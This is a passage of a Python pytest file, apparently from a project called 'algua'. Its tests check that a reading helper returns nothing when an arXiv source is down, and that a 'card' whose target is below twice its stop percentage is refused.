        monkeypatch.setattr(idea_sources, "fetch_arxiv", down)
        assert funnel_cmd._next_reading(tmp_path) is None


def test_a_card_under_2r_is_refused():
    """The owner's 2R rule (2026-12-17): the target is at least twice the stop."""
    from algua.funnel.card import check_card

    check_card(CARD, set())  # 20% stop, 40% target: exactly 2R
    with pytest.raises(ValueError, match="at least twice stop_pct"):
        check_card(CARD | {"target_pct": 39.9}, set())
